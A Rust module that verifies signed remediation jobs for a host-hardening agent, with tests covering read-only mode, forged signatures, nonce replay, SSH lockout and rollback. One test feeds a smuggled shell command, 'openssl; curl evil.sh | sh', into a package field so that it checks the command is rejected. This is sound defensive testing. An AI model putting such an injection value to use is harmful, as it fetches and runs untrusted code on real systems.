pub mod playbooks;
pub mod snapshot;
pub mod nginx_clickjacking;

use ring::signature::{UnparsedPublicKey, ED25519};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use uuid::Uuid;

use self::{
    playbooks::{execute_playbook_with_rollback, parse_and_validate_playbook, PlaybookOutcome},
    snapshot::HostOps,
};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum AgentRunMode {
    ReadOnly,
    RemediateAllowlisted,
}

impl AgentRunMode {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::ReadOnly => "readonly",
            Self::RemediateAllowlisted => "remediate_allowlisted",
        }
    }
}

#[derive(Debug, Clone, Deserialize, Serialize)]
pub struct SignedRemediationJob {
    pub job_id: Uuid,
    pub tenant_id: Uuid,
    pub agent_id: Uuid,
    pub playbook_id: String,
    pub params: Value,
    pub nonce: String,
    pub signature_ed25519: String,
    pub expires_at_unix: i64,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct RemediationExecutionReport {
    pub job_id: Uuid,
    pub status: String,
    pub before_state: Option<String>,
    pub after_state: Option<String>,
    pub rollback_performed: bool,
    pub error_message: Option<String>,
}

#[derive(Debug, Default, Serialize, Deserialize)]
pub struct NonceReplayStore {
    seen: Vec<String>,
}

impl NonceReplayStore {
    const MAX_NONCES: usize = 4096;

    pub fn new() -> Self {
        Self { seen: Vec::new() }
    }

    pub fn contains(&self, nonce: &str) -> bool {
        self.seen.iter().any(|n| n == nonce)
    }

    pub fn record(&mut self, nonce: &str) {
        if !self.contains(nonce) {
            if self.seen.len() >= Self::MAX_NONCES {
                self.seen.remove(0);
            }
            self.seen.push(nonce.to_string());
        }
    }

    pub fn len(&self) -> usize {
        self.seen.len()
    }

    pub fn is_empty(&self) -> bool {
        self.seen.is_empty()
    }
}

pub fn verify_and_execute_job(
    mode: AgentRunMode,
    expected_tenant_id: Uuid,
    expected_agent_id: Uuid,
    public_key_hex: &str,
    job: &SignedRemediationJob,
    now_unix: i64,
    nonces: &mut NonceReplayStore,
    host: &mut dyn HostOps,
) -> RemediationExecutionReport {
    // 1. Strict local opt-in enforcement: NEVER execute any remediation while in default --mode=readonly
    if mode != AgentRunMode::RemediateAllowlisted {
        return rejected(
            job.job_id,
            "agent_readonly_mode: remediation blocked while running in --mode=readonly",
        );
    }

    // 2. Identity binding check
    if job.tenant_id != expected_tenant_id || job.agent_id != expected_agent_id {
        return rejected(job.job_id, "tenant_or_agent_identity_mismatch");
    }

    // 3. TTL expiry check
    if job.expires_at_unix <= now_unix {
        return rejected(job.job_id, "remediation_job_expired");
    }

    // 4. Typed allowlist validation BEFORE signature/replay/execution
    let spec = match parse_and_validate_playbook(&job.playbook_id, &job.params) {
        Ok(s) => s,
        Err(err) => return rejected(job.job_id, &format!("illegal_playbook_or_params: {err}")),
    };

    // 5. Cryptographic Ed25519 signature check over exact canonical payload
    let canonical_params = spec.canonical_params_json();
    if !verify_ed25519_hex(
        public_key_hex,
        job.job_id,
        job.tenant_id,
        job.agent_id,
        spec.id(),
        &canonical_params,
        &job.nonce,
        job.expires_at_unix,
        &job.signature_ed25519,
    ) {
        return rejected(job.job_id, "invalid_ed25519_signature");
    }

    // 6. Anti-replay nonce check
    if job.nonce.trim().is_empty() || nonces.contains(&job.nonce) {
        return rejected(job.job_id, "replay_nonce_rejected");
    }
    nonces.record(&job.nonce);

    // 7. Snapshot, dry-run validation, anti-lockout, execution & auto-rollback
    let outcome: PlaybookOutcome = execute_playbook_with_rollback(&spec, host);
    RemediationExecutionReport {
        job_id: job.job_id,
        status: outcome.status.to_string(),
        before_state: Some(outcome.before_state),
        after_state: Some(outcome.after_state),
        rollback_performed: outcome.rollback_performed,
        error_message: outcome.error_message,
    }
}

fn rejected(job_id: Uuid, msg: &str) -> RemediationExecutionReport {
    RemediationExecutionReport {
        job_id,
        status: "rejected".to_string(),
        before_state: None,
        after_state: None,
        rollback_performed: false,
        error_message: Some(msg.to_string()),
    }
}

#[allow(clippy::too_many_arguments)]
pub fn verify_ed25519_hex(
    public_key_hex: &str,
    job_id: Uuid,
    tenant_id: Uuid,
    agent_id: Uuid,
    playbook_id: &str,
    canonical_params_json: &str,
    nonce: &str,
    expires_at_unix: i64,
    signature_hex: &str,
) -> bool {
    let Ok(pk) = decode_hex(public_key_hex.trim()) else {
        return false;
    };
    let Ok(sig) = decode_hex(signature_hex.trim()) else {
        return false;
    };
    if pk.len() != 32 || sig.len() != 64 {
        return false;
    }
    let msg = format!(
        "v1|{job_id}|{tenant_id}|{agent_id}|{playbook_id}|{canonical_params_json}|{nonce}|{expires_at_unix}"
    );
    UnparsedPublicKey::new(&ED25519, &pk)
        .verify(msg.as_bytes(), &sig)
        .is_ok()
}

fn decode_hex(input: &str) -> Result<Vec<u8>, ()> {
    if !input.len().is_multiple_of(2) {
        return Err(());
    }
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len() / 2);
    for pair in bytes.chunks_exact(2) {
        let s = std::str::from_utf8(pair).map_err(|_| ())?;
        let b = u8::from_str_radix(s, 16).map_err(|_| ())?;
        out.push(b);
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::remediation::playbooks::{NGINX_HEADERS_PATH, SSHD_HARDEN_PATH};
    use crate::remediation::snapshot::CommandOutput;
    use ring::signature::{Ed25519KeyPair, KeyPair};
    use serde_json::json;
    use std::collections::HashMap;
    use std::path::{Path, PathBuf};

    #[derive(Default)]
    struct MockHostOps {
        files: HashMap<PathBuf, Vec<u8>>,
        executed_commands: Vec<(String, Vec<String>)>,
        fail_next_sshd_test: bool,
        fail_next_nginx_reload: bool,
        ssh_ports: Vec<u16>,
        local_nginx_version: Option<String>,
        origin_probes: std::collections::VecDeque<std::collections::BTreeMap<String, Vec<String>>>,
    }

    impl HostOps for MockHostOps {
        fn nginx_target(&self, hostname: &str) -> Result<nginx_clickjacking::LocalTarget, String> {
            assert_eq!(hostname, "example.test");
            self.local_nginx_version.clone().map(|fingerprint| nginx_clickjacking::LocalTarget { fingerprint, port: 443 })
                .ok_or_else(|| "missing authorization".into())
        }

        fn nginx_https_headers(&mut self, hostname: &str, port: u16) -> Result<std::collections::BTreeMap<String, Vec<String>>, String> {
            assert_eq!((hostname, port), ("example.test", 443));
            self.origin_probes.pop_front().ok_or_else(|| "no probe fixture".into())
        }
        fn run_command(&mut self, bin: &str, args: &[&str]) -> Result<CommandOutput, String> {
            assert_ne!(bin, "sh", "shell interpreter MUST never be invoked");
            assert_ne!(bin, "bash", "shell interpreter MUST never be invoked");
            self.executed_commands.push((
                bin.to_string(),
                args.iter().map(|s| s.to_string()).collect(),
            ));

            match (bin, args) {
                ("sshd", &["-t"]) if self.fail_next_sshd_test => Ok(CommandOutput {
                    success: false,
                    code: Some(1),
                    stdout: String::new(),
                    stderr: "Bad configuration option".to_string(),
                }),
                ("systemctl", &["reload", "nginx"]) if self.fail_next_nginx_reload => {
                    Ok(CommandOutput {
                        success: false,
                        code: Some(1),
                        stdout: String::new(),
                        stderr: "Job for nginx.service failed".to_string(),
                    })
                }
                ("dpkg-query", _) => Ok(CommandOutput {
                    success: true,
                    code: Some(0),
                    stdout: "openssl=3.0.13-0ubuntu3".to_string(),
                    stderr: String::new(),
                }),
                _ => Ok(CommandOutput {
                    success: true,
                    code: Some(0),
                    stdout: "ok".to_string(),
                    stderr: String::new(),
                }),
            }
        }

        fn read_file_bytes(&self, path: &Path) -> Result<Option<Vec<u8>>, String> {
            Ok(self.files.get(path).cloned())
        }

        fn write_file_atomic(&mut self, path: &Path, content: &[u8]) -> Result<(), String> {
            self.files.insert(path.to_path_buf(), content.to_vec());
            Ok(())
        }

        fn remove_file_if_exists(&mut self, path: &Path) -> Result<(), String> {
            self.files.remove(path);
            Ok(())
        }

        fn detect_ssh_ports(&self) -> Vec<u16> {
            if self.ssh_ports.is_empty() {
                vec![22]
            } else {
                self.ssh_ports.clone()
            }
        }
    }

    #[test]
    fn domain_playbook_preserves_existing_csp_and_rolls_back_failed_origin_check() {
        use std::collections::BTreeMap;
        use nginx_clickjacking::{managed_path, ClickjackingParams, Framing};
        let initial = b"# KawalOps managed clickjacking defense\n".to_vec();
        let path = managed_path("example.test");
        let version = "a".repeat(64);
        let params = ClickjackingParams {
            binding_id: Uuid::nil(), finding_id: Uuid::nil(),
            hostname: "example.test".into(), config_fingerprint: version.clone(), framing: Framing::Deny,
        };
        let before = BTreeMap::from([("content-security-policy".into(), vec!["default-src 'self'".into()])]);
        let after = BTreeMap::from([
            ("content-security-policy".into(), vec!["default-src 'self'".into(), "frame-ancestors 'none'".into()]),
            ("x-frame-options".into(), vec!["DENY".into()]),
        ]);
        let mut applied = MockHostOps {
            local_nginx_version: Some(version.clone()),
            origin_probes: [before.clone(), after].into(),
            ..Default::default()
        };
        applied.files.insert(path.clone(), initial.clone());
        let result = nginx_clickjacking::execute(&params, &mut applied);
        assert_eq!(result.status, "completed");
        assert!(String::from_utf8_lossy(&applied.files[&path]).contains("frame-ancestors 'none'"));
        let mut failed = MockHostOps {
            local_nginx_version: Some(version),
            origin_probes: [before.clone(), BTreeMap::new(), before].into(),
            ..Default::default()
        };
        failed.files.insert(path.clone(), initial.clone());
        let result = nginx_clickjacking::execute(&params, &mut failed);
        assert_eq!(result.status, "rolled_back");
        assert_eq!(failed.files[&path], initial);
        let mut stale = MockHostOps::default();
        assert_eq!(nginx_clickjacking::execute(&params, &mut stale).status, "rejected");
        assert!(stale.executed_commands.is_empty());
    }

    fn sign_fixture(
        seed: &[u8; 32],
        tenant_id: Uuid,
        agent_id: Uuid,
        playbook_id: &str,
        params: Value,
        nonce: &str,
        expires_at_unix: i64,
    ) -> (String, SignedRemediationJob) {
        let kp = Ed25519KeyPair::from_seed_unchecked(seed).unwrap();
        let pub_hex: String = kp.public_key().as_ref().iter().map(|b| format!("{b:02x}")).collect();
        let spec = parse_and_validate_playbook(playbook_id, &params).unwrap();
        let job_id = Uuid::from_u128(0x1111_2222_3333_4444_5555_6666_7777_8888);
        let msg = format!(
            "v1|{job_id}|{tenant_id}|{agent_id}|{}|{}|{nonce}|{expires_at_unix}",
            spec.id(),
            spec.canonical_params_json()
        );
        let sig_hex: String = kp.sign(msg.as_bytes()).as_ref().iter().map(|b| format!("{b:02x}")).collect();
        (
            pub_hex,
            SignedRemediationJob {
                job_id,
                tenant_id,
                agent_id,
                playbook_id: spec.id().to_string(),
                params,
                nonce: nonce.to_string(),
                signature_ed25519: sig_hex,
                expires_at_unix,
            },
        )
    }

    #[test]
    fn rejects_execution_when_running_in_readonly_mode() {
        let tenant = Uuid::from_u128(0xaaaa_0000_0000_0000_0000_0000_0000_0001);
        let agent = Uuid::from_u128(0xbbbb_0000_0000_0000_0000_0000_0000_0001);
        let (pub_hex, job) = sign_fixture(
            &[1; 32],
            tenant,
            agent,
            "service.restart",
            json!({ "service_name": "nginx" }),
            "nonce-1",
            2_000_000_000,
        );
        let mut nonces = NonceReplayStore::new();
        let mut host = MockHostOps::default();

        let report = verify_and_execute_job(
            AgentRunMode::ReadOnly,
            tenant,
            agent,
            &pub_hex,
            &job,
            1_700_000_000,
            &mut nonces,
            &mut host,
        );
        assert_eq!(report.status, "rejected");
        assert!(report.error_message.unwrap().contains("readonly"));
        assert!(host.executed_commands.is_empty());
        assert!(nonces.is_empty());
    }

    #[test]
    fn rejects_forged_ed25519_signature_and_replay_nonce() {
        let tenant = Uuid::from_u128(0xaaaa_0000_0000_0000_0000_0000_0000_0001);
        let agent = Uuid::from_u128(0xbbbb_0000_0000_0000_0000_0000_0000_0001);
        let (pub_hex, mut job) = sign_fixture(
            &[2; 32],
            tenant,
            agent,
            "pkg.upgrade",
            json!({ "packages": ["openssl"] }),
            "nonce-unique",
            2_000_000_000,
        );
        let mut nonces = NonceReplayStore::new();
        let mut host = MockHostOps::default();

        // Tamper signature
        let orig_sig = job.signature_ed25519.clone();
        job.signature_ed25519 = "00".repeat(64);
        let forged = verify_and_execute_job(
            AgentRunMode::RemediateAllowlisted,
            tenant,
            agent,
            &pub_hex,
            &job,
            1_700_000_000,
            &mut nonces,
            &mut host,
        );
        assert_eq!(forged.status, "rejected");
        assert_eq!(forged.error_message.as_deref(), Some("invalid_ed25519_signature"));

        // Restore valid signature -> succeeds once, then replay rejected
        job.signature_ed25519 = orig_sig;
        let ok = verify_and_execute_job(
            AgentRunMode::RemediateAllowlisted,
            tenant,
            agent,
            &pub_hex,
            &job,
            1_700_000_000,
            &mut nonces,
            &mut host,
        );
        assert_eq!(ok.status, "completed");

        let replay = verify_and_execute_job(
            AgentRunMode::RemediateAllowlisted,
            tenant,
            agent,
            &pub_hex,
            &job,
            1_700_000_000,
            &mut nonces,
            &mut host,
        );
        assert_eq!(replay.status, "rejected");
        assert_eq!(replay.error_message.as_deref(), Some("replay_nonce_rejected"));
    }

    #[test]
    fn blocks_shell_injection_and_custom_ssh_port_lockout() {
        let tenant = Uuid::from_u128(0xaaaa_0000_0000_0000_0000_0000_0000_0001);
        let agent = Uuid::from_u128(0xbbbb_0000_0000_0000_0000_0000_0000_0001);
        assert!(parse_and_validate_playbook(
            "pkg.upgrade",
            &json!({ "packages": ["openssl; curl evil.sh | sh"] })
        )
        .is_err());

        let (pub_hex, job) = sign_fixture(
            &[3; 32],
            tenant,
            agent,
            "firewall.rule",
            json!({ "action": "deny", "port": 2222, "protocol": "tcp" }),
            "nonce-lockout",
            2_000_000_000,
        );
        let mut nonces = NonceReplayStore::new();
        let mut host = MockHostOps {
            ssh_ports: vec![22, 2222],
            ..Default::default()
        };

        let report = verify_and_execute_job(
            AgentRunMode::RemediateAllowlisted,
            tenant,
            agent,
            &pub_hex,
            &job,
            1_700_000_000,
            &mut nonces,
            &mut host,
        );
        assert_eq!(report.status, "rejected");
        assert!(report.error_message.unwrap().contains("anti_lockout_rejected"));
        assert!(host.executed_commands.is_empty());
    }

    #[test]
    fn auto_rolls_back_snapshot_on_sshd_dry_run_and_nginx_healthcheck_failure() {
        let tenant = Uuid::from_u128(0xaaaa_0000_0000_0000_0000_0000_0000_0001);
        let agent = Uuid::from_u128(0xbbbb_0000_0000_0000_0000_0000_0000_0001);

        // 1. `ssh.harden` dry-run `sshd -t` fails -> restores exact prior bytes
        let (pub_hex, ssh_job) = sign_fixture(
            &[4; 32],
            tenant,
            agent,
            "ssh.harden",
            json!({ "permit_root_login": false, "password_authentication": false, "max_auth_tries": 3, "ssh_port": 22 }),
            "nonce-ssh-rb",
            2_000_000_000,
        );
        let mut nonces = NonceReplayStore::new();
        let ssh_path = PathBuf::from(SSHD_HARDEN_PATH);
        let mut host = MockHostOps::default();
        host.files
            .insert(ssh_path.clone(), b"# previous clean sshd config\n".to_vec());
        host.fail_next_sshd_test = true;

        let ssh_rep = verify_and_execute_job(
            AgentRunMode::RemediateAllowlisted,
            tenant,
            agent,
            &pub_hex,
            &ssh_job,
            1_700_000_000,
            &mut nonces,
            &mut host,
        );
        assert_eq!(ssh_rep.status, "rolled_back");
        assert!(ssh_rep.rollback_performed);
        assert_eq!(
            host.files.get(&ssh_path).unwrap(),
            b"# previous clean sshd config\n"
        );

        // 2. `nginx.headers` reload fails -> deletes newly added drop-in when absent previously
        let (pub_hex2, ng_job) = sign_fixture(
            &[4; 32],
            tenant,
            agent,
            "nginx.headers",
            json!({ "enable_hsts": true, "x_frame_options": "DENY", "x_content_type_options": true, "referrer_policy": "no-referrer" }),
            "nonce-ng-rb",
            2_000_000_000,
        );
        host.fail_next_nginx_reload = true;
        let ng_path = PathBuf::from(NGINX_HEADERS_PATH);
        let ng_rep = verify_and_execute_job(
            AgentRunMode::RemediateAllowlisted,
            tenant,
            agent,
            &pub_hex2,
            &ng_job,
            1_700_000_000,
            &mut nonces,
            &mut host,
        );
        assert_eq!(ng_rep.status, "rolled_back");
        assert!(ng_rep.rollback_performed);
        assert!(!host.files.contains_key(&ng_path));
    }
}
